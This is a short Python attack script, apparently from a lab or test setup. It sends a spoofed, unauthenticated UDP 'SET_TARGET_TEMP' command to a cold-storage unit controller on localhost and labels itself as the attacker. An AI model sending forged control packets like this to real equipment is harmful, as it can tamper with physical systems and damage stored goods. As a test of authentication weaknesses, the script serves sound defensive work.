import json
import socket
import time

SERVER_ADDR = ("127.0.0.1", 9005)


def send_rogue_command():
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:
        malicious_packet = {
            "seq": 999,
            "node_id": "COLD_UNIT_01",
            "type": "COMMAND",
            "command": "SET_TARGET_TEMP",
            "temp_c": 18.5,
            "auth_token": "missing_or_unverified",
        }
        sock.sendto(json.dumps(malicious_packet).encode("utf-8"), SERVER_ADDR)
        print("[ATTACKER] Sent rogue UDP SET_TARGET_TEMP (18.5C) command.")


if __name__ == "__main__":
    time.sleep(1)
    send_rogue_command()